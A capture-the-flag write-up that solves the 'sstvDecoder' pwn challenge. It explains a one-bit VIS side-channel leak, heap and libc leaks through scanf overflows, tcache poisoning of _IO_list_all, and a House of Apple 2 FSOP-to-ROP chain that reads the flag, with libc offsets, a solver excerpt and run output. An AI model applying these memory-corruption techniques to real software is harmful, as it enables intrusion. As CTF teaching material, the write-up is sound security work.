# sstvDecoder - BackdoorCTF 2026

| Player | Team | Division | Category |
|---|---|---|---|
| zham | 0xZen | Open | Pwn |

**Flag:** `flag{th3y_s41d_n0_l34k_th3y_w3r3_br0k3_4nd_wr0ng_a4l13d}`

---

## 1. What we got

The card was a Pwn challenge (348 pts, author Rafay) called sstvDecoder: a service that stores WAV files in three slots, converts them as Slow Scan TV (Robot36) and unloads them.

`handout (8).zip` contains `challenge` (26,184 bytes) and `lib/` with `libc.so.6`, `libm.so.6`, `libcrypto.so.3` and `ld-linux-x86-64.so.2`. There is no `run.sh`, so the service just runs the binary against the bundled glibc 2.39. Remote: `nc 136.71.32.116 6023`.

The menu is four options:

```
1) upload     file name, wav size, wav data, prints sha256, then notes
2) convert    parse the wav and decode Robot36, prints vis or "decoded successfully"
3) unload     free the slot
4) quit
```

The decoded image is never printed. The only data-dependent output the decoder gives us is the VIS value, which turns out to be enough.

---

## 2. Recon

`analyze.py` dumps the ELF header, symbols, strings, the seccomp BPF and the interesting offsets from the bundled libc:

```
path        : challenge (26184 bytes)
class       : ELF64 little-endian x86-64, ET_DYN
PIE         : yes
NX          : yes
RELRO       : yes
BIND_NOW    : no (partial RELRO)
```

Not stripped, no debug info, stack canary. Globals and the decoder functions all have names:

| Symbol | Address | What it is |
|---|---|---|
| `slots` | `0x6100` | array of 3 slot struct pointers |
| `slot_size` | `0x6120` | array of 3 sizes |
| `parse_wav` | `0x1429` | RIFF/WAVE parser |
| `find_leader` | `0x1a80` | finds the 1900 Hz SSTV leader |
| `read_vis` | `0x1b9b` | reads the 7 VIS bits, returns the value |
| `decode_robot36` | `0x1d9a` | find_leader + read_vis + image decode |
| `is_safe_filename` | `0x2667` | rejects `/`, `..`, control bytes |
| `do_upload` | `0x27ea` | allocates and stores a slot |
| `do_convert` | `0x2c10` | parse_wav + decode_robot36 |
| `do_unload` | `0x2d25` | frees the slot |
| `install_seccomp` | `0x2e66` | BPF filter |
| `main` | `0x2f81` | menu loop |

![recon](assets/01-recon.png)

The seccomp filter (57 instructions at `0x4240`) kills everything by default, explicitly kills `execve`/`execveat`, and allows 23 syscalls including `read`, `write`, `writev`, `open`, `openat`, `close`, `fstat`, `lseek`, `mmap`, `brk`, `rt_sigreturn`, `exit`, `exit_group`. So no shell, but `open`/`read`/`write` are all allowed and a ROP chain can read the flag.

Each slot is a `malloc(0x48)` struct (chunk size `0x50`):

```
struct slot {
  +0x00  char name[0x20];
  +0x20  void *data;      // malloc(size)
  +0x28  char notes[0x20];
};
```

Upload does `scanf("%s", name)`, `scanf("%zu", &size)`, `read(0, buf, size)` (binary safe), prints the SHA-256 of the data, then `scanf("%s", notes)`. Both `%s` calls are unbounded heap overflows, and `scanf("%s")` stops at whitespace (`09 0a 0b 0c 0d 20`) but happily stores NUL bytes. The `read()` of the WAV data is fully binary safe.

The bundled libc offsets we ended up needing:

| Symbol / gadget | Offset |
|---|---|
| `unsorted_chunks` (main_arena+0x60) | `0x204b20` |
| `_IO_list_all` | `0x2054c0` |
| `_IO_2_1_stderr_` | `0x2054e0` |
| `_IO_wfile_jumps` | `0x203228` |
| `setcontext` | `0x4a960` |
| pivot `mov rsp, rbx; mov rdi, [rsp]; test rdi, rdi; je; call setcontext` | `0x5ef84` |
| `pop rdi; ret` | `0x10c08d` |
| `pop rsi; ret` | `0x110b7d` |
| `pop rdx; xor eax, eax; pop rbx; pop r12; pop r13; pop rbp; ret` | `0xb513c` |
| `pop rax; ret` | `0xdd337` |
| `syscall; ret` | `0x99096` |
| `open` / `read` / `write` | `0x11b3f0` / `0x11bd20` / `0x11c830` |

---

## 3. The only output is one VIS bit

`decode_robot36` calls `find_leader`, then `read_vis`. `read_vis` looks for the 1900 Hz leader and then reads 7 bits of 30 ms each; bit `i` is `goertzel(1100 Hz) > goertzel(1300 Hz)` over the samples at `pos0 + i*w`, where `w = int(0.03*rate)` and `pos0 = leader + 2*int(0.3*rate) + int(0.01*rate) + w`. If the result is 8 it prints `Your image was decoded successfully.`, otherwise it prints `unsupported or invalid SSTV mode (vis=%d)`.

That `%d` is the whole exploit surface. The printed value contains bit 6, which is a single comparison of two Goertzel magnitudes over a 15-sample window (at rate 500, `w = 15`). The magnitudes are linear in every sample inside the window:

```
M(f) = | sum_{n=0..14} x_n * e^{-i n omega_f} |
```

If only the last sample `X` in the window is unknown and the other 14 are fixed by us, both `M1100` and `M1300` are of the form `|A + X * e^{-i 14 omega_f}|`, and after squaring the comparison `M1100 > M1300` becomes a linear inequality `a*X + b > 0`. The sign of `a` depends on the tuning samples, and by picking the free samples and the sample rate we can put the root `r = -b/a` anywhere in `[T, T+1)`, so

```
bit6 = 1  <=>  X > T     (X treated as a signed 16-bit sample)
```

`probe_oracle.py` shows it for `T = 0x1234`: the bit flips exactly between `X = 0x1234` and `X = 0x1235`. Sixteen queries of a binary search over `T in [-32768, 32767]` reconstruct one 16-bit word of memory exactly.

![oracle probe](assets/02-oracle.png)

![vis oracle](assets/06-vis-oracle.png)

To make the decoder read the memory we want, we build a fake WAV inside the slot's data buffer through the notes overflow. `parse_wav` gives us `data_off` and `nsamples`; the sample array starts right at the data pointer we choose, and the leader is a few samples of a 1900 Hz tone we write ourselves. The window positions `0..9` are the tuning samples (computed offline for each threshold `T`), positions `10..13` are the four bytes of a chunk size field (`0x31` in stage 1, `0x421` in stage 2), and position `14` is the unknown word `X`. The fake chunk size sits inside the same window so the window itself stays valid while the unknown word is read.

For the tuning, the target comparison only needs the 14 known samples; for each `T` the helper searches over a few free sample slots (the ones outside the chunk header and the unknown word) and a small set of rates to find a configuration where `a > 0` and the root lands in `[T, T+1)`. The right panel of the figure below is the real solve run: the threshold `T` used at each of the 16 queries for the six leaked words, with the search narrowing towards each word.

---

## 4. Stage 1: heap leak

Heap layout with `size0 = 0x400` (this is deterministic on glibc 2.39; the tcache per-thread struct takes the first `0x290` chunk):

```
H = heap_base + 0x2a0
struct0  H+0x000   data0  H+0x050 (0x400)
struct1  H+0x460   B1     H+0x4b0 (0x640)   <- slot1 data
struct2  H+0xb00   data2  H+0xb50 (0x20)
top      H+0xb70
```

Setup is `upload 0 (0x400)`, `upload 1 (0x640)`, `upload 2 (0x20)`.

The trick is a zero-initialised notes overflow from slot 1: the notes buffer starts at `H+0x488` and `scanf("%s")` appends a NUL at the end. With a notes string of length `0x698`, the terminator lands on `H+0xb20`, which is the low byte of `slot2->data` (`H+0xb50`). It becomes `H+0xa60 = B1 + 0x5b0`. Call that address `X`.

Now, per query:

1. upload slot 2 (`0x20`) so `data2` exists at `H+0xb50`.
2. Build B1 (the 0x640 bytes of slot 1 data) with a WAV header, the leader, the tuning samples and a fake chunk header at `X-0x10` with size `0x31` (tcache 0x30).
3. unload slot 1, then upload slot 1 (`0x640` data, notes length `0x698`) so the notes overflow rewrites B1 with the new data and re-zeroes `slot2->data` to `X`.
4. unload slot 2: frees `X` with size `0x31`. The tcache 0x30 bin is empty, so glibc writes the safe-linked NULL `X >> 12 = heap_base >> 12` at `X` (and the tcache key at `X+8`).
5. convert slot 1: `parse_wav(B1, 0x640)` reads the crafted header, and the sample window ending at `X` compares `X` against the threshold `T`. Output is `vis = 8 + bit6*64` (with bits 0..5 chosen by the tuning too, or just `vis & 64`).

The unknown word `X` is the 16-bit word of `heap_base >> 12`; `X+8` is the tcache key, which we never need. Three words at `X, X+2, X+4` give the full 36-bit `K = heap_base >> 12`, so `heap_base = K << 12` and `H = heap_base + 0x2a0`.

96 queries total (16 per word, 6 words), each query is one pipelined round trip.

![heap leaks](assets/07-heap-leaks.png)

---

## 5. Stage 2: libc leak

Stage 2 turns `slot1->data` into `H+0x50` (the old data0 buffer) and frees a fake `0x420` chunk `T = H+0x450` into the unsorted bin, so its `fd` becomes `libc + 0x204b20` (the unsorted bin head in main_arena). Then the same VIS oracle reads `T, T+2, T+4`.

Setup:

- LC1 upload slot 2 (`0x20`).
- LC2 unload slot 1: frees B1 (0x650, unsorted) and struct1 (tcache 0x50).
- LC3 upload slot 1 (`0x640`, notes `0x6a0`). The notes overflow repairs the B1 chunk header (`0x651` at `H+0x4a8`), writes two fake next-chunk headers (`0x21` at `H+0x868` and `H+0x888`, required so the later `free(T)` passes the next-chunk checks), and writes `slot2->data = T = H+0x450` at `H+0xb20` with the NUL terminator at `0x6a0`.
- LC4 unload slot 0: frees data0 (0x410, tcache 0x410) and struct0 (tcache 0x50).
- LC5 upload slot 0 (`0x400`, notes `0x460`): the notes write `0x411` at the data0 chunk size, `0x421` at `H+0x448` (the size field of fake chunk `T`), and `slot1->data = H+0x50` at `H+0x480`.
- LC6 unload slot 2: `free(T)` with size `0x421` goes to the unsorted bin (too big for tcache), writing `fd = bk = libc + 0x204b20` at `H+0x450`.

Per query: unload slot 0, upload slot 0 (`0x400`) with D0 that carries the WAV header and the fake size `0x421` at `D0[0x3f8:0x400]`, then convert slot 1. `parse_wav(slot1->data = H+0x50, 0x640)` now decodes over `data0`; the window's unknown word is `X = H+0x450 + 2j`, i.e. the unsorted `fd`. Three words give `P = libc + 0x204b20`, and `libc = P - 0x204b20`. The real run gave `P = 0x7837b8004b20`, so `libc = 0x7837b7e00000`.

---

## 6. Stage 3: tcache poisoning, `_IO_list_all`, FSOP, ROP

With `H` and `libc` known, the notes overflow becomes an arbitrary write through tcache poisoning:

| Step | Action | Effect |
|---|---|---|
| A | upload slot 2 (`0x410`) | data lands on `T = H+0x450`; repairs struct1 chunk (`0x51`), `struct1->data = B1`, B1 header (`0x651`) |
| B | unload slot 1 | B1 -> unsorted, struct1 -> tcache 0x50 |
| C | upload slot 1 (`0x1000`) | Region B at `B = H+0xb80` from the top chunk; contains the fake FILE, wide_data, wide_vtable, setcontext frame, ROP chain and path strings |
| D | unload slot 2 | `free(T)` -> unsorted, struct2 -> tcache 0x50 |
| D2 | upload slot 2 (`0x48`) | splits `T`; `slot2->data = X = H+0x450` |
| E | unload slot 2 | tcache 0x50: `[X, struct2]` |
| F | unload slot 0 | tcache 0x50: `[H, struct2, X]`, head `H`, count 3 |
| G | upload slot 0 (`0x400`, notes `0xae0`) | notes overflow reaches `struct2->fd` at `H+0xb00` (notes offset `0xad8`) and writes `enc = target ^ K`; malloc pops `H` and `data0`, head is now `struct2 -> target`, count 2 |
| H | upload slot 2 (`0x48`) | malloc pops struct2, then returns `target`; `read(0, target, 0x48)` writes the payload: `_IO_list_all = F`, and `stderr->_flags = 0xfbad2086` |

`target = libc + 0x2054c0` (`_IO_list_all`) has to be chosen so the safe-linked encoding `target ^ (H>>12)` contains no whitespace bytes, otherwise `scanf("%s")` would stop early. `choose_target` tries `_IO_list_all` first, then `-0x10`, `-0x20`, `-0x30`, `-0x40`; the write lands at `libc+0x2054c0` either way. In the real run the encoding was clean for `libc+0x2054c0` directly.

Then menu option 4 calls `exit(0)`, which runs the FSOP chain (House of Apple 2 style):

```
exit(0) -> __run_exit_handlers -> _IO_cleanup -> _IO_flush_all_lockp
  fp = _IO_list_all = F
  _mode = 1 > 0, wide_data->_IO_write_ptr = 1 > _IO_write_base = 0
  vtable = _IO_wfile_jumps (inside the __libc_IO_vtables range, passes the check)
  -> _IO_wfile_overflow(F, EOF)
       flags & 8 == 0, flags & 0x800 == 0, wide _IO_write_base == 0
       -> _IO_wdoallocbuf(F)
            wide _IO_buf_base == 0, flags & 2 == 0
            -> call [[wide_data+0xe0]+0x68] = wide_vtable[0x68] = libc+0x5ef84
```

The gadget at `libc+0x5ef84` is `mov rsp, rbx; mov rdi, [rsp]; test rdi, rdi; je ...; call setcontext`. It is reached with `rbx = F` (from the vtable call path), so `rsp = F`, `rdi = [F] = S`, and `setcontext(S)` loads `rsp = [S+0xa0] = R`, `rip = [S+0xa8] = pop rdi; ret`, and the ROP chain starts.

Region B layout:

| Offset in B | Contents |
|---|---|
| `+0x000` | fake FILE `F`: `[F] = S`, `_chain = NULL`, `_lock = L`, `_wide_data = W`, `_mode = 1`, vtable = `_IO_wfile_jumps` |
| `+0x100` | wide_data `W`: write_base 0, write_ptr 1, buf_base 0, `_wide_vtable = V` |
| `+0x200` | wide_vtable `V`: `V[0x68] = libc+0x5ef84` |
| `+0x280` | lock `L` (zeros) |
| `+0x290` | fldenv area `E`: control word `0x037f` |
| `+0x300` | setcontext frame `S`: `rsp = R`, `rip = pop rdi; ret`, `fldenv = E`, `mxcsr = 0x1f80` |
| `+0x500` | ROP chain `R` |
| `+0xe00` | path strings: `flag`, `flag.txt`, `/flag`, `/flag.txt`, `./flag`, `/home/ctf/flag`, `/home/ctf/flag.txt`, and the `PWNED!\n` marker |
| `+0xf00` | read buffer `BUF` |

The ROP chain does `write(1, "PWNED!\n", 7)`, then for each of the 7 paths `open(path, 0)`, `read(3, BUF, 0x100)`, `write(1, BUF, 0x100)`, and finally `exit(0)`. All of these syscalls are allowed by the filter.

![tcache poison](assets/08-tcache-poison.png)

![fsop rop](assets/09-fsop-rop.png)

The chain was validated offline first in `sim_stage3.py`, which replays every malloc/free and then walks the exact glibc FSOP logic and emulates the ROP syscalls:

![fsop sim](assets/04-fsop-sim.png)

---

## 7. Solve run

`solve.py` does the three stages on one connection. All menu commands are pipelined (stdin/stdout are unbuffered) and the client only waits when it needs the result of `convert` or the final `quit`, so each query is a single round trip. The remote is ~260 ms away, and the whole run took about 72 seconds:

![leaks](assets/03-leaks.png)

![solve](assets/05-solve.png)

```
[*] attempt 1: connecting to 136.71.32.116:6023
[*] zero-init done (slot2->data low byte zeroed)
  sample 0 = 60 (0x3c) in 16 queries
  sample 1 = -10624 (0xd680) in 16 queries
  sample 2 = 5 (0x5) in 16 queries
[*] heap leak: K=0x5d680003c  H=0x5d680003c2a0
[*] stage 2 setup: LC1 upload slot2
[*] stage 2 setup: LC3 upload slot1 (0x640, notes 0x6a0)
[*] stage 2 setup: LC4 unload0
[*] stage 2 setup: LC5 upload slot0 (0x400, notes 0x460)
[*] stage 2 setup: LC6 unload2
[*] stage 2 setup done (T = H+0x450 freed into unsorted)
  sample 0 = 19232 (0x4b20) in 16 queries
  sample 1 = -18432 (0xb800) in 16 queries
  sample 2 = 30775 (0x7837) in 16 queries
[*] libc leak: P=0x7837b8004b20
[*] leaks done in 66.8s
[*] libc base = 0x7837b7e00000
[*] _IO_list_all -> F=0x5d680003ce20 (write at libc+0x2054c0)
[*] stage 3 done in 71.6s, triggering exit() via menu 4 ...
[*] received 1799 bytes
[+] FLAG: flag{th3y_s41d_n0_l34k_th3y_w3r3_br0k3_4nd_wr0ng_a4l13d}
```

The 1799 bytes are `PWNED!\n` followed by seven `0x100`-byte read buffers. The flag is at offset 775, and four of the seven paths found the same file.

The core of stage 3:

```python
# F: free slot0 -> tcache 0x50 head = H (count 3)
assert sim.unload(0) == 'slot 0 released'

# G: upload slot0 with notes overflow poisoning struct2->fd (H+0xb00)
toff, target, enc = choose_target(libc, K)       # target = libc+0x2054c0, enc = target ^ K
notes = bytearray(b'A' * 0xad8) + p64(enc)
assert sim.upload(b'n', 0x400, b'\x00' * 0x400, bytes(notes)) == 'uploaded into slot 0'

# H: upload slot2 -> data = target; write _IO_list_all = F
payload = bytearray(0x48)
payload[0:8] = p64(F)
payload[0x20:0x24] = struct.pack('<I', 0xfbad2086)   # keep stderr flags sane
assert sim.upload(b'n', 0x48, bytes(payload), b'x') == 'uploaded into slot 2'
```

---

## 8. Flag

```
flag{th3y_s41d_n0_l34k_th3y_w3r3_br0k3_4nd_wr0ng_a4l13d}
```

Solver: `solve.py` (attached), one connection, first attempt. Helper scripts: `analyze.py` (recon and libc offsets), `probe_oracle.py` (threshold oracle), `sim_full.py` + `sim_stage3.py` + `heapsim.py` (glibc 2.39 heap and FSOP simulator used to design the stages offline), `oracle_math.py` (tuning search), `client.py`. Working notes are in `notes.md`.

## 9. Notes / what I learned

- The printed VIS value is a one-bit comparator: tune the known samples around an unknown 16-bit word and `vis & 64` becomes `X > T`, so 16 queries leak one word.
- The NUL terminator of `scanf("%s")` is a free single-byte zero write; using it on the low byte of a slot data pointer redirects the decoder to our own buffer.
- glibc 2.39 tcache has no next-chunk checks on free, so a fake `0x31` or `0x421` chunk in the sample buffer is enough to get the safe-linked heap shift and then the unsorted libc pointer.
- With `execve` blocked, House of Apple 2 (`_IO_wfile_jumps` -> `_IO_wdoallocbuf` -> `setcontext`) plus an `open`/`read`/`write` ROP is a clean way to read the flag.
